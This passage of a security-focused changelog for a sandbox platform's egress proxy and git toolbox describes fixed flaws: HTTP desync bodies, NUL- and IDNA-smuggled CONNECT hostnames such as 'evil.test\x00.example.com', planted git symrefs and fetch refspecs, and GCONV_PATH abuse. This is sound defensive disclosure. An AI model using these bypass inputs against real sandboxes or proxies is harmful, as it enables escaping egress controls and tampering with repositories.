`http_bridge.py` and `tls_bridge.buffered` re-exports it. The docstrings of `src/sandfort/egress/proxy.py` and `src/sandfort/egress/after_admission.py` say the bridge is built only with the secret (no line added, `proxy.py` stays at 370 lines). `docs/egress-v2-design.md` section 4.7 and the egress part of `docs/security.md` say the name versus TLS gap is closed only for an `egress_tls` host on a proxy with the secret, and that every other entry still compares the CONNECT name only. Tests first: `tests/test_egress_http_bridge_b13.py` (loopback proxy and a TLS h11 origin that records the raw bytes it got: every refusal with nothing upstream, the SNI, Host and CONNECT three-way cases, rules per request on keep-alive and for two pipelined requests in one TLS record, both framings both ways with a body split across records, HEAD, 204, 304 and 1xx, HTTP/1.0 read until close, a close in the middle of a body, ambiguous answers, unasked bytes, a slow head, and logs without path or header text), `tests/test_egress_tunnels_terminated_b13.py` (the narrowed-rule 403 inverted into admission with the rule recorded, a rule edit closes a terminated tunnel and an unchanged rule keeps it, and the secret alone builds the bridge) and a docstring line in `tests/test_egress_tls_bridge_b13.py`.
- B13-1g review fixes (round 115 lane L9, only on a proxy started with `SANDFORT_EGRESS_TLS_SECRET`, which no released deployment has, so no released deployment changes). BREAKING for such a proxy only. Migration: a client that sends a body on GET, HEAD or OPTIONS, or a `Forwarded`, `X-Forwarded-Host` or override header, to an `egress_tls` host must stop doing so, and nothing is needed on a proxy without the secret. (1) A request inside a terminated tunnel is also refused when a host could read it differently from the rule check (new `src/sandfort/egress/http_forward.py`, `forward_problem`). A GET, HEAD or OPTIONS request (any letter case) with a `Transfer-Encoding` or a `Content-Length` other than 0 gets 400 and nothing reaches the host. Before, its body was forwarded, and a host that ignores the body length on such a request (the CL.0 and TE.0 desync class) ran the body as a second request that no rule had checked. A `Forwarded` or `X-Forwarded-Host` header gets 403 on every terminated host. `X-HTTP-Method-Override`, `X-HTTP-Method` and `X-Method-Override` get 403 when the entry lists methods, and `X-Original-URL` and `X-Rewrite-URL` get 403 when it lists path prefixes. A method or path carried in the query or the body, and a POST, PUT, PATCH or DELETE body that the host reads as a second request, stay outside the check (stated in `docs/security.md` and `docs/egress-v2-design.md` section 4.7). (2) An HTTP/1.1 answer with neither `Content-Length` nor `Transfer-Encoding` (its body ends when the host closes) is now sent with `Connection: close` and ends the tunnel, as an HTTP/1.0 answer already was. Before, the tunnel stayed open after it and the sandbox's next request was dropped without an answer. (3) Such a close-delimited body is completed toward the sandbox only after the host's TLS close_notify. When the host's stream ends with a bare TCP FIN (which a party on the path can inject), the proxy aborts the sandbox connection instead of ending the body, so the sandbox never sees a cut body as complete (`http_forward.closed_cleanly`, log reason `upstream_truncated`). (4) The tunnel now ends as soon as the host closes while no request is open, or the sandbox goes away while an answer is on its way. Before, both cases held the tunnel record, its connection slots and the upstream socket until the idle timeout (300 s by default), and a sandbox that reused a connection the host had closed got no answer. (5) The docstring of `src/sandfort/egress/http_rules.py` no longer says that nothing imports it. Tests first: the new `tests/test_egress_http_bridge_desync_b13.py` (the lane's first test file is at the 400-line limit) covers bodies on GET, HEAD and OPTIONS with a CL.0 and a TE.0 body that holds a DELETE request line, a zero length and a POST body that still pass, each override header refused and passed by rule, hop-by-hop headers dropped from a 103 and a 200 with `Connection: close` passed on exactly once, a close-delimited HTTP/1.1 answer, a HEAD and a 204 answer without a length that keep the tunnel, a close-delimited body cut by a TCP FIN without close_notify, and a host close and a sandbox abort that end the tunnel well before a 3 s idle timeout.

#### Round 114 (after tag v0.1.0-beta.95)
- B123a (refactor, no behaviour change). The git toolbox result types, argv builders, status parser and failure mapping moved from `src/sandfort/toolbox/git.py` into the new `src/sandfort/toolbox/git_output.py`, and `git.py` re-exports them, so every name that other modules and tests import from `sandfort.toolbox.git` keeps working (the internal `ERROR_EXCERPT_CHARS`, `COMMAND_NOT_FOUND_EXIT_CODE`, `_excerpt` and `_parse_branch` now live only in `git_output`) and `git.py` drops from 537 to 378 lines. `refuse_unsafe_config` stays bound and called in the `sandfort.toolbox.git` namespace. The moved names are explicit re-exports (`name as name`), so `mypy --strict` importers of `credential_overrides`, `FileStatus`, `is_git_missing` or `clone_argv` from `sandfort.toolbox.git` still type-check, and `__all__` keeps `credential_overrides`. `tests/test_toolbox_git_exports_b123.py` pins that moved names are the same objects in both modules, that `__all__` still lists the earlier names, and the line limits.
- B13 phase 1c (new module, nothing calls it yet). `src/sandfort/egress/tls_ca.py` holds the per-sandbox TLS CA of `docs/credential-injection-design.md` section 4.2 as pure functions with no I/O. The CA key is ECDSA P-256, derived with HKDF-SHA256 from the TLS secret (passed as an argument; the `SANDFORT_EGRESS_TLS_SECRET` setting comes with phase 1b) with info `sandfort/egress/tls-ca/v1|<sandbox_id>|<epoch>` and reduced into [1, n-1]. Subject, serial and key identifier come from the same inputs, so the proxy issues leaves that chain to the api's CA certificate without reading it (ECDSA signatures are randomized, so two CA certificates for one sandbox and epoch differ in bytes, not in name, key or key id). The CA has critical `basicConstraints CA:true, pathlen:0` and critical `keyUsage keyCertSign` only, no name constraints, and is valid from `issued_at` minus 300 s for the lifetime the caller passes (the egress token lifetime). `ca_certificate_pem` returns the certificate only. A leaf has one DNS SAN, EKU serverAuth, keyUsage digitalSignature, a fresh random P-256 key, a random serial and 24 h validity. `issue_leaf` refuses an IP literal (any name whose last label is all digits or `0x` hex, the WHATWG IPv4 rule the allowlist validator uses, so `127.1` and `0x7f000001` too), a leading-dot domain, a wildcard, a trailing dot, a port, a non-ASCII name and an empty or over-253-character name with `ValueError`. `LeafCache` is an LRU of 1024 entries keyed by sandbox, epoch and host, so a new epoch never gets a leaf of the old CA, and a leaf within 1 h of expiry is reissued. The cache checks the sandbox id and epoch on a hit too (`True` and `1.0` are refused, not served the epoch 1 leaf). No error message or repr carries the secret or a leaf key, and a secret that is not valid UTF-8 is refused with a plain `ValueError` that carries neither the secret nor the `UnicodeEncodeError`. `cryptography>=44` is now a direct dependency (it was installed through `pyjwt[crypto]` already). Tests: `tests/test_egress_tls_ca_b13.py`, which builds chains with `cryptography`'s RFC 5280 verifier and runs an in-memory `ssl` handshake with `VERIFY_X509_STRICT`. Termination itself is phase 1f.
- B13-1d (credential injection phase 1d, docs/credential-injection-design.md section 11). The egress proxy now reads the v2 policy route: `PolicyClient` posts to `/internal/egress/v2/policies` and signs the request MAC over that path (`POLICY_PATH_V2`, `src/sandfort/egress/policy_client.py`). A v2 record carries the sandbox's allowlist in `rules` and its TLS hosts in `tls`, parsed into `PolicyRecord.tls` and `PolicyEntry.tls` (`TlsHost(host, methods, path_prefixes)` in `src/sandfort/egress/policy_wire.py`): missing or `null` is `None` (no `egress_tls`), an empty list is an empty tuple. A signed `tls` that fails the api's own create checks (`check_egress_tls`: a host that is not a host entry of the rules, a domain or CIDR host, a repeated host, a bad method or path prefix) or that has wrong types, an upper-case or IP host or an unknown key marks that record `malformed` (`PolicyRecord.malformed`, `PolicyEntry.malformed`), so a lookup of that sandbox is `PolicyUnavailable` (503) and is never read as "no tls". Before, the proxy read the v1 route, which answers an `egress_tls` sandbox with no rules, so every proxy refused all of that sandbox's traffic, plain allowlisted hosts included. Now the plain hosts of such a sandbox tunnel as for any other sandbox. A CONNECT to a host listed under `tls` is refused with 403 before any slot or dial (`refuse_terminated` in `src/sandfort/egress/admission.py`, detail `host is not in the allowlist: host needs TLS termination, not available on this proxy`, counted under the existing `allowlist` reason class), because this proxy has no TLS bridge yet (phase 1f). `Seen` records `terminate` and the policy epoch before the refusal, for 1f to take over at that point. The step 11 re-check refuses the same way, and a policy change that adds a TLS host closes an open plain tunnel to it (`src/sandfort/egress/tunnels.py`). The cache change callback now also fires when only `tls` differs (the api bumps the generation on such a change anyway). A sandbox without `egress_tls` is decided exactly as before. `src/sandfort/egress/proxy.py` is unchanged (380 lines). The v1 route keeps answering for older proxies. The `egress_tls` schema, SDK and MCP texts that say every proxy refuses such a sandbox are not changed in this lane. Tests: `tests/test_egress_policy_v2_read_b13.py` (new, including a lookup against the real v2 route), and the expected path and MAC in `tests/test_egress_policy_client_v2.py`.
- B13-1d review fixes. (1) A CONNECT target name may now hold only letters, digits, dots, hyphens and underscores; any other character is refused with 400 before the policy lookup (`check_target_name` in `src/sandfort/egress/admission.py`, reason class `malformed`). The rule match and the TLS check compared the raw request text, while the resolver (`getaddrinfo`) maps or drops other characters: IDNA nameprep turns `ap\xadi.example.com` (soft hyphen) and `\xaapi.example.com` into `api.example.com`, a `\097` escape is decoded, and a NUL ends the name. A sandbox with a domain rule could so open a plain tunnel to a host listed under `tls`, and, since before this round, reach any public host past its allowlist: `evil.test\x00.example.com` matched the `.example.com` rule and resolved `evil.test` (checked on macOS with `loop.getaddrinfo`; the denied-network vetting of the resolved address still applied). Allowlist and `tls` entries were already ASCII host names, so no admitted target is lost. (2) A record whose `tls` the proxy rejects no longer fails the whole signed response: only that sandbox is refused (503), its last successful refresh is not advanced and its open tunnels close at once (`unparsable policy`), while the other sandboxes of the same batch of up to 256 refresh normally. Before, one such record (for example an api that adds a `tls` rule field before its proxies are upgraded) failed the refresh of the whole batch, and after `max_stale_s` the sweep closed the tunnels of every sandbox in it, sandboxes without `egress_tls` included. Other malformed fields still fail the whole response. (3) Tests now pin that `Seen.epoch` comes from the policy entry and that a `tls`-only change runs the change callback. Tests: `tests/test_egress_policy_v2_read_b13.py`.
- Migration (B13-1d). (BREAKING) for operators: a proxy of this release against an api without the v2 policy route (before `v0.1.0-beta.92`) gets an unsigned 404 and answers 503 for every sandbox. Upgrade the api first, then the proxies. (BREAKING) for sandbox code: a CONNECT target name with a character outside letters, digits, dots, hyphens and underscores is now refused with 400; send internationalized names in their IDNA `xn--` form.
- B13-1d follow-up (text only, no behaviour change). Every text about `egress_tls` now matches the round 114 proxy. No proxy terminates TLS yet: a proxy of round 114 or later admits the plain hosts of `egress_allowlist` and refuses every host listed in `egress_tls` with 403, and a proxy older than round 114 refuses all of the sandbox's traffic (before, the texts said every current proxy refuses the plain hosts too). The refusal compares the CONNECT name only (`PolicyEntry.terminates`), so another admitted name (a domain rule or another host entry), a CIDR rule or an IP-literal CONNECT, or a different SNI or Host inside an opaque tunnel can reach the same server and is not refused by the TLS rule. Changed: the `egress_tls` OpenAPI descriptions (`NOT_ENFORCED_NOTE` in `src/sandfort/api/schemas/egress_tls.py`, so `openapi/sandfort.v1.json` and `site/docs/openapi.json` are regenerated), the domain docstring, the Python SDK (`create_sandbox` docstring, `egress_tls.py`, and the briefing: with a non-empty `egress_tls` list it says the egress_tls hosts are refused and the other allowlist hosts are reachable only through a current proxy, with an empty list it no longer says every connection is refused), the TypeScript `EgressTlsRule` doc comment, the MCP `create_sandbox` tool description and `mcp_server/README.md`, `docs/operations.md`, one sentence on the opaque-tunnel limit in `docs/security.md`, and the status lines of phases 1c and 1d, with the list of the phase 1 sub-phase labels, in `docs/credential-injection-design.md`. The docs site pages (`site/docs/operations.html`) are not rebuilt in this lane and still carry the round 108 wording until the integration rebuilds them with `scripts/build_docs_site.py`. Tests first: `tests/test_egress_tls_text_b13.py` (no stale wording in ten files, the 403 and older-proxy statement, the opaque-tunnel limit, no claim that TLS is terminated), and `tests/test_sdk_briefing_tls_r108.py` and `tests/test_mcp_egress_tls_r108.py` updated.
- B130 (Low, B128 debug). (BREAKING) A credentialed push or pull now refuses with 422 (field `remote_url`) when the repository config has a `remote.<name>.fetch` that is not the identity mapping `refs/heads/<n>:refs/remotes/<name>/<n>` (a destination elsewhere, under another remote's directory or under another name in its own, since the server deletes only `refs/remotes/<remote>/<branch>` before a push and a symref planted at another destination would still be followed), a key with no value, or a destination with a `.` or `..` path part. A destination-less refspec (no colon, or nothing after it) and a negative refspec (`^...`) stay allowed. On git 2.56 and newer a push to a url that matches one configured remote updates that remote's tracking ref through its fetch refspec, so a planted `remote.origin.fetch=+refs/heads/main:refs/heads/victim` made a plain push move `victim`, a branch of the sandbox's own repository. The guard is `git_config_guard.py` (new `config_entries`, `config_keys` is built on it), the listing runs from the existing `refuse_unsafe_config` call. The answer adds a fixed hint and never echoes the value or the key. The check is a snapshot: a process running in the sandbox can edit the config after it, and an uncredentialed push is not guarded. Not closed: a second remote whose url equals the pushed url, with a symref planted under its own `refs/remotes/<other>/`, is not seen by this check and not deleted by the pre-push delete, so a git 2.56 push can still move another local branch (open, new backlog item from the round 114 review; the fix touches `git.py`). Migration: a repository whose config maps a remote's fetch anywhere but `refs/remotes/<remote>/<name>` (for example into `refs/heads/*`, `refs/tags/*`, another remote's directory or a renamed ref) must use the default `+refs/heads/*:refs/remotes/<remote>/*` or `+refs/heads/<n>:refs/remotes/<remote>/<n>` before a credentialed call, or the call runs without a credential. `docs/security.md` and the `git_refs.py` module docstring name B130.
- B97a (first half of B97, Medium, round 110 red team). New pure module `src/sandfort/toolbox/git_pull.py` (149 lines, no exec, imports nothing from `sandfort.toolbox.git`): `pull_mode(entries, branch)` makes the merge or rebase choice of `git pull` from the `(key, value)` pairs of the repository's `git config --list --no-includes -z` listing (the listing the config guard already reads, parsed by `config_entries`), and `merge_argv(git, repo, mode, overrides, target)` builds `git -C <repo> <overrides> merge --no-edit [--ff | --ff-only | --no-ff] <target>` or `git -C <repo> <overrides> rebase [--rebase-merges] <target>`. The rules follow git: `branch.<checked-out branch>.rebase` wins over `pull.rebase` and only the winning key is parsed. A boolean value (`true`, `yes`, `on`, a nonzero integer, a key with no value) gives a rebase or a merge. `merges` or `m` give `--rebase-merges`, and `interactive` or `i` give a plain rebase (what `rebase -i` does under the pinned no-op editor). `pull.ff=only` gives `--ff-only` and beats a configured rebase, `pull.ff=false` gives `--no-ff` and `pull.ff=true` gives `--ff`, and each flag overrides the repository's `merge.ff` and `branch.<b>.mergeoptions` as it does for `git pull`. When neither a rebase key nor `pull.ff` is set, git refuses a diverged history ("Need to specify how to reconcile divergent branches") and otherwise merges with no ff flag, so `merge.ff` and `mergeoptions` still decide. The mode then carries `refuse_divergent`, and `ancestry_argvs(git, repo, overrides, target)` gives the two `merge-base --is-ancestor` calls (HEAD into the target and back) whose both exiting 1 is that diverged history, for B97b to refuse before the flagless merge. A later duplicate key wins. A value git would die on (for example `preserve`, `Merges` or `pull.ff=Only`) answers 422 with a fixed message that does not echo the value. Not wired into `_sync` yet, so no request behaves differently this round. Splitting a credentialed pull into a credentialed fetch and an uncredentialed merge or rebase is B97b (round 115). The resolver matches the form a credentialed `_sync` pull runs, `git pull <remote_url> <branch>`, with the target `FETCH_HEAD` of `git fetch <remote_url> <branch>`, which keeps the merge subject of `git pull` ("Merge branch '<b>' of <url>"). It does not match a named-remote pull under rebase: `git pull origin main` rebases from the fork point in the tracking ref's reflog and drops a commit upstream rewrote, while `rebase FETCH_HEAD` replays it, so a named-remote pull would need `merge-base --fork-point` as the rebase base. Merging `refs/remotes/<remote>/<b>` gives the same tree and parents under "Merge remote-tracking branch 'refs/remotes/<remote>/<b>'".
- Tests first: `tests/test_toolbox_git_pull_plan_b97.py`. Precedence and value tables, the no-echo 422, `config_entries`, `merge_argv`, and the module's size and imports. The parity table uses real host git (git 2.39.5, `file://` remotes in `tmp_path`, no network, no credential). For 15 configs (`pull.rebase` unset, `false`, `true`, `merges` and `interactive`; `branch.main.rebase` over `pull.rebase` both ways; `pull.ff` `only`, `false` and `true`; `pull.rebase=true` with `pull.ff=only`; `merge.ff=false`, `merge.ff=only`, `branch.main.mergeoptions=--no-ff`, and `merge.ff=false` with `pull.ff=true`) and 7 histories (up to date, fast-forward, local ahead, diverged, conflict, local merge commit, upstream force-pushed over a commit the clone has), `git pull <url> main` in one clone and `git fetch <url> main`, the divergence refusal and the `merge_argv` of `FETCH_HEAD` in a twin clone give the same HEAD, tree, parents and subjects, and the same exit status class (105 cases). A pin test shows the named-remote rebase difference on the force-pushed history.
- B74 (Low, client report 2026-11-29), server phase 1. A git url that carries a password in its userinfo (`https://user:secret@host/r.git`, any scheme) now answers 422 `VALIDATION_ERROR` located at the field that holds it: the clone `url`, a push or pull `remote` given as a url, or `remote_url`, with or without a credential, before anything runs in the sandbox. The 422 names the field and never echoes the url or the password, and the password reaches neither the audit chain nor the api log. Before, the clone url went to git as given, so git wrote the password to `remote.origin.url` and showed it in the sandbox's process list. Extra slashes after the scheme do not hide the password (`https:///user:secret@host/r.git` answers 422 too, because git and curl skip them and still send `user:secret` as Basic auth). A bare `user@` stays accepted and is stripped for the audit row as before, in the clone `url` and in a push or pull `remote`. The check lives in the new `src/sandfort/toolbox/git_url_policy.py` and the request models (`src/sandfort/api/schemas/toolbox_git.py`).
- B74, credentialed http. A credentialed clone, push or pull to an `http://` url on a host that is not loopback still runs in this release, and the api logs one warning naming the action and the host (never the token or the userinfo). The warning is logged for the request before the toolbox validates it, so it says a credential sent there travels in clear text, not that it was sent. The clone, push and pull bodies take a new optional `allow_insecure_http` (strict boolean, default false) that declares the choice and silences the warning. https and loopback http (`localhost`, 127.0.0.0/8, `::1`) are silent, and an uncredentialed http clone is unchanged. A later release refuses a credentialed `http://` url to a remote host unless `allow_insecure_http` is true. The field is additive in `openapi/sandfort.v1.json` (the operation count stays 92). The Python and TypeScript SDK warnings follow in round 115.
- B90 (Info, client report 2026-11-29). `credential.username` now takes at most 256 characters and `credential.token` at most 8192, on clone, push and pull. A longer value answers 422 `VALIDATION_ERROR` at `credential.username` or `credential.token`, echoes neither value and runs nothing. The branch refspec half needs no change: a credential requires `remote_url`, and `check_ref_name` already refuses a refspec branch there.
- Tests first: `tests/test_git_credential_https_b74.py` and `tests/test_git_credential_lengths_b90.py`. `tests/test_toolbox_git.py::test_token_never_reaches_audit_logs_or_responses` and `tests/test_toolbox_git_r58.py::test_userinfo_in_remote_url_never_reaches_the_argv_or_audit` now expect 422 with no exec for the password urls.
- Migration. (BREAKING, B74) A caller that put a token in a git url (`https://user:token@host/r.git` in `url`, `remote` or `remote_url`) now gets 422. Send the token as `credential.token` and the user name as `credential.username` (with `remote_url` for push and pull), and give the url without userinfo. (B90) A credential token longer than 8192 characters or a user name longer than 256 now answers 422. A credentialed call to an `http://` git host that is not loopback should move to https, or set `allow_insecure_http: true` for a trusted private network before the later release that refuses it.
- B136 (Low, Search Console mail of 2026-11-26). The api tells crawlers to stay out. `GET /robots.txt` (and `HEAD`) answers 200 `text/plain` with exactly `User-agent: *` and `Disallow: /` (`src/sandfort/api/robots.py`): no key, no rate-limit token, no audit row, and `include_in_schema=False`, so the exported OpenAPI spec is unchanged (92 operations on 71 paths). Every answer of the api app now carries `X-Robots-Tag: noindex`, errors (401, 404, 405, 422, 429, 5xx), `/healthz`, `/metrics`, the docs pages and the console included, set next to the other fixed headers in `SecurityHeadersMiddleware` (`src/sandfort/api/security_headers.py`); a route that sets its own `X-Robots-Tag` keeps it. The preview proxy, the proxy's web terminal page and the worker-role app are separate ASGI apps that do not run that middleware: they get neither the header nor a `robots.txt` in this change. Tests first: `tests/test_robots_b136.py`; `tests/test_unknown_query_params_r36.py` lists `/robots.txt` among the GET routes without a query guard. No migration: no caller or operator breaks (a reverse proxy that already serves its own `/robots.txt` in front of the api keeps doing so; only an answer from the api itself gains the header).
- **typescript sdk: a malformed `apiKey` is refused with fixed text (B125, 2026-12-01).** `Transport`
  and `BinaryChannel` now pass the key through `checkedApiKey` (`sdk/typescript/src/validation.ts`):
  surrounding whitespace is trimmed, then a key with anything but printable ASCII (inner spaces,
  tabs, newlines, control or non-ASCII characters) throws `ValidationError` ("apiKey is malformed:
  ..."), never echoing the key. The same check as the Python SDK (B113), including the characters trimmed
  (the set Python's `str.strip()` removes, not JS `trim()`). `Transport` also keeps the key in a
  `#apiKey` field, so `util.inspect(client)` and `JSON.stringify(client)` no longer print it.
  Before, such a key reached the
  `Authorization` header as is. (BREAKING) for a caller that passed a key with inner whitespace or
  non-ASCII characters. Migration: pass the key exactly as issued (`sf_...`). Pinned by
  `sdk/typescript/tests/api-key-header-b125.test.ts` and `tests/test_ts_api_key_header_b125.py`.
- B135 (Medium, SMW monthly memo 2026-12). No change to the server start in this release: `prod` already refuses to start without `SANDFORT_AUDIT_CHAIN_KEY` since round 79 (`55e0b60b`). The refusal is the preflight finding `UNKEYED_AUDIT_CHAIN_MESSAGE` (`src/sandfort/preflight.py`), run by `python -m sandfort.main` for every role (one `error:` line, exit 2), by `create_app` and by the serve lifespan. The override stays `SANDFORT_UNKEYED_AUDIT_CHAIN_ACKNOWLEDGED=true`, which starts with the unkeyed chain and logs the existing warning. The `SANDFORT_ALLOW_UNKEYED_AUDIT_CHAIN` name from the backlog item is not added, because a second name for the same switch would leave two spellings in operator configs. The finding names both variables and never a key, and a set key under 32 bytes fails the settings load without echoing it. Outside `prod` nothing changes. The admin CLI does not run the start gate: `migrate`, `audit-verify` and the other commands that write no audit rows run in `prod` without the key, so a refused install can still be repaired, and `doctor` reports the gap as a `FAIL` (the commands that write audit rows refuse, see the review entry below). What was wrong is the deploy kit. `deploy/selfhost/sandfort.env.example`, the `deploy/k8s/configmap.yaml` header and the `deploy/k8s/api.yaml` comment said a `prod` start without the key only warns. They now mark the key REQUIRED in `prod` and name the override, `deploy/selfhost/INSTALL.md` says so after the secret commands, and `docs/operations.md` lists the key among the preflight blockers, adds an "Audit chain key" row to the start gate table, corrects the `doctor` list (neither key is a `FAIL` in `prod` unless acknowledged) and says what `audit-verify` reports after a key is added. `docs/security.md`, `docs/governance.md` and `docs/audit-for-reviewers.md` already described the refusal and are unchanged. The docs site is not rebuilt in this lane. Tests first: `tests/test_chain_key_gate_b135.py` (the entry point for all roles, the acknowledgement and its warning, no key in any message, the admin CLI in `prod` without the key, the shipped env example refused only for the chain key, and the deploy kit and guide wording).
- Migration (B135). (BREAKING) since round 79 for a `prod` install set up from the old kit comments without `SANDFORT_AUDIT_CHAIN_KEY`: the start is refused. Set the key (at least 32 bytes, for example `openssl rand -hex 32`) on every `api` and `worker` process and keep it stable, or set `SANDFORT_UNKEYED_AUDIT_CHAIN_ACKNOWLEDGED=true` to keep the unkeyed chain. Rows written before the key stay unkeyed and are not rewritten. `audit-verify` still accepts them (and counts them) while `SANDFORT_AUDIT_CHAIN_ACCEPT_UNKEYED` is true, the default, but only before an org's first keyed row, and until an org writes its first keyed row its unkeyed newest row is a `hash_mismatch` finding (exit 3). The steps are in `docs/governance.md`.
- B135 review. (BREAKING) The admin commands that write audit rows (`bootstrap`, `create-org`, `create-key`, `revoke-key`, `set-quota`, `audit-reanchor`) now refuse in `prod` without `SANDFORT_AUDIT_CHAIN_KEY`, unless `SANDFORT_UNKEYED_AUDIT_CHAIN_ACKNOWLEDGED=true`, with exit 1 and the start gate's own finding prefixed by "refused, this command writes audit rows and". Before, a shell without the key on a keyed install appended an unkeyed row after the org's keyed rows, and `audit-verify` then reported a `hash_mismatch` (exit 3) on every run until `audit-reanchor`. The check is `audit_writer_settings` in `src/sandfort/admin_provision_audit.py`, which reuses `audit_key_findings` from the preflight. `migrate`, `audit-verify`, `audit-export`, `doctor` and `repair-labels` stay ungated. Outside `prod` nothing refuses, and `docs/operations.md` says the admin shell must carry the server's key there too. Both copy-paste `kubectl create secret generic sandfort-secrets` commands (`deploy/k8s/README.md`, `docs/operations.md`) now create `SANDFORT_AUDIT_CHAIN_KEY`, with a sentence that a `prod` pod refuses to start without it. Before, an operator who followed them got a pod in CrashLoopBackOff. `docs/operations.md` no longer says a cluster without the audit keys "still starts". `README.md` and `docs/operations.md` no longer say "dev and test log a warning": outside `prod` the server starts with no warning (`doctor` reports a `WARN`), and `test` is not a valid `SANDFORT_ENVIRONMENT`. The docs site is not rebuilt in this lane. Tests first: `tests/test_chain_key_review_b135.py`.
- Migration (B135 review). (BREAKING) for scripts that run `bootstrap`, `create-org`, `create-key`, `revoke-key`, `set-quota` or `audit-reanchor` with `SANDFORT_ENVIRONMENT=prod` and no chain key: they now exit 1. Run them with the server's `SANDFORT_AUDIT_CHAIN_KEY` in the environment (for example `docker compose exec api ...` or `kubectl exec` into the api pod, which carry it), or set `SANDFORT_UNKEYED_AUDIT_CHAIN_ACKNOWLEDGED=true` where the install deliberately keeps an unkeyed chain.

#### Round 113 (after tag v0.1.0-beta.94, findings B50, B51, B76 SDK half, B77, B84, B98, B100, B102, B105, B112, B113, B116, B119, B120, B121, B122, B128 and B129)
- TypeScript SDK `@sandfort/sdk` 0.2.5 (`package.json`, `package-lock.json`, `src/version.ts`): `downloadFile({ maxBytes })`, `downloadFileStream`, `DownloadOptions`, `sinceHead` / `maxAgeMs` on `verifyExport` and `verifyHead`, `sinceHeadToJson`, `sinceHeadFromJson`, `sinceHeadFromVerification` and the `stale_head` reason (B77, B84). 0.2.4 stays the published version until the next tag.
- B128 (Medium, public CI for `v0.1.0-beta.94`, run 46536565489). Before a push with `remote_url` and a named remote, the server now also deletes `refs/remotes/<remote>/<branch>` with `git update-ref --no-deref -d` (the B120 delete, now for both actions). Git 2.56.0 started to update the remote-tracking ref during a push to a url that is the push url of exactly one configured remote (release note: "When the push remote is specified as a URL, the fetch refspec of a uniquely matching configured remote is now used to find and update the remote-tracking branch"), and it writes that ref through a symbolic ref. On git 2.56.1 (the Ubuntu runner) a tracking ref that sandbox code had turned into a symref to `refs/heads/victim` made the push move `victim` (reflog "update by push"), so round 112's B109 test failed there. The git that runs is the one in the sandbox image, so the beta was exposed whenever an image ships git 2.56 or newer. The delete runs in its own exec with the pinned listing env and no helper; the post-push `update-ref --no-deref` stays. Checked with git 2.56.1 and 2.47.3 in Docker and 2.39.5 on the host. A planted `remote.<remote>.fetch` can still steer that git 2.56 push update to another local ref (B130).
- B129 (tests). `tests/test_code_context_interrupt.py::test_a_cell_can_catch_the_interrupt_and_the_kernel_goes_on` failed on 3 of 30 public CI runs (2026-11-24, 2026-11-27, 2026-11-30). The kernel writes its busy marker before the cell enters its `try`, so an interrupt sent on the marker alone could land outside it (exit 1, nothing printed). The cell now prints a line from inside its `try` and the test waits for that line before it interrupts. No retries. Under load (20 busy loops, 25 runs each) the old test failed once and the new one never.
- B119 (Medium, round 112 review). Every credentialed exec now passes `-c push.followTags=false` and `-c push.pushOption=` (an empty value clears the configured list; checked on git 2.39 against a bound repo with `receive.advertisePushOptions` and a `pre-receive` hook). Before, repository config written in the sandbox could make a credentialed push also send an annotated tag (`push.followTags`) or a push option that a receiving CI hook reads as an instruction (`push.pushOption`), independent of the explicit refspec round 112 pinned. Nothing is refused, so no call that worked before fails.
- B121 (Low, round 112 review). The `env -u` prefix of every credentialed exec now also removes `GCONV_PATH`, `LOCPATH`, `NLSPATH`, `LD_DEBUG_OUTPUT` and `LD_BIND_NOW`. `GCONV_PATH` makes glibc load the gconv modules of a directory the sandbox picks, and git reaches iconv for settings such as `i18n.commitEncoding`. `docs/security.md` no longer says these names are "neither set nor cleared".
- B120 (Low, round 112 review). Before a pull with `remote_url` and a named remote fetches into `refs/remotes/<remote>/<branch>`, the server now deletes that ref with `git update-ref --no-deref -d`, in an exec of its own with no helper. Before, a tracking ref that sandbox code had turned into a symbolic ref to `refs/heads/<other>` made the force-fetch move that other branch (git 2.39). The delete covers a symbolic ref planted before the call; the delete and the fetch are separate execs, so a process still running in the sandbox can plant it again between them (live-process class, B13). This is done ahead of the fetch and merge split (B97), which need not repeat it. If the fetch fails the tracking ref stays deleted until the next successful pull or push.
- B98 (Low, round 111 review). Every credentialed exec now pins `-c credential.useHttpPath=true`, so git prints the repository path in its password prompt (`Password for 'https://bot@host/acme/r.git': `, checked on git 2.39), and the askpass helper answers only the prompt for the bound path (git shows a decoded path without leading or trailing slashes, a query and a fragment as written). A partial clone's promisor remote (`remote.<x>.promisor`, `extensions.partialclone`) at another path of the bound host no longer receives the token for a lazy fetch (real git test with a missing blob), and neither does a bundle uri. The refusals of round 111 stay as a second barrier. No new 422. The helper also answers the Git LFS endpoint of the bound repository (`<path>/info/lfs`, and `<path>.git/info/lfs` when the bound path has no `.git` suffix), because with `credential.useHttpPath=true` git-lfs prompts with that path during the smudge step of a pull; a private LFS repository would otherwise fail with 401 (review of this round; git-lfs is not installed on the development host, so this is worked out from git-lfs's credential handling and tested at the askpass level, a run with real git-lfs is still open as B127). (BREAKING) only for a remote that redirects to another path, see Migration.
- B116 (Low, round 112 review). Decision: `core.worktree` stays refused on credentialed calls. A submodule checkout always sets it in `.git/modules/<name>/config`, so `path` set to a submodule checkout answers 422. The 422 message now says that a submodule checkout cannot be pushed or pulled with a credential (it still names no key). Documented in `docs/security.md`, the `remote_url` text of the OpenAPI spec, the Python SDK git docstring, the TypeScript README and the `remoteUrl` JSDoc. Tested with a real submodule.
- B105 (Low, docs). "Key rotation and cascade" in `docs/security.md` now follows `docs/connect-guide.md`: mint the replacement with an admin key that is not the old key, because a replacement minted by the old key dies on a later `revoke --cascade` of the old id (the cascade also runs for an already revoked key).
- API text. The `remote_url` field text in `openapi/sandfort.v1.json` (regenerated from the app) and the copies under `site/docs/` (`openapi.json`, `openapi.json.sha256`) say that the helper is bound to the path and that a submodule checkout cannot be used with a credential.
- Tests first: `tests/test_toolbox_git_push_options_b119.py`, `tests/test_toolbox_git_symref_b120.py`, `tests/test_toolbox_git_promisor_b98.py`, `tests/test_toolbox_git_submodule_b116.py` and `tests/test_security_docs_rotation_r113.py` (real git on the host through `tests/git_redteam_support.py`, whose bound server now logs each request), `tests/test_toolbox_git_env_r112.py` (cleared names and docs text) and `tests/test_docker_git_gconv_b121.py` (`-m docker`, `python:3.12-slim`: glibc `iconv` reads a `gconv-modules` alias from `GCONV_PATH`, and not under the prefix). No local image has glibc together with git and a compiler, so the docker test shows the mechanism with `iconv`, not a planted module run by git.
